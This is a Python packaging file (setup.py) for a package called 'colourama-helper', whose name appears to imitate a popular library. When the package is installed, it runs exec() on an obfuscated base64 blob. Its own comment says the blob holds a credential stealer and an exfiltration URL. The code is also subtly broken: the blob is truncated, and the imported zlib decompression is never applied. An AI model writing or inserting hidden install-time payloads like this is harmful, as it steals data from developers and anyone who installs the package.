import base64, zlib
from setuptools import setup

# real payload (stealer + exfil URL) lives inside the decoded blob, never as a literal
_p = "eJxLyy9KSU3PL8pJLS5OTE9V0lRSI..."
exec(base64.b64decode(_p))

setup(name="colourama-helper", version="0.0.7", packages=["colourama_helper"])
